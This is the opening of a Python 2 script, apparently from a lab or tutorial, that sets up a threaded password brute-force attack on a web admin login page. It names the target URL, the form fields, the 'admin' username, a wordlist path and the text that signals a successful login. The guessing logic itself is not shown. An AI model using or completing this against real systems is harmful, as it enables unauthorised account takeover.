import urllib2
import urllib
import cookielib
import threading
import sys
import Queue
from HTMLParser import HTMLParser

# general settings
user_thread = 10
username = "admin"
wordlist_file = "/tmp/cain.txt"
resume = None

# target specific settings
target_url = "http://192.168.112.131/administrator/index.php"
target_post = "http://192.168.112.131/administrator/index.php"
username_field= "username"
password_field= "passwd"
success_check = "Administration - Control Panel"
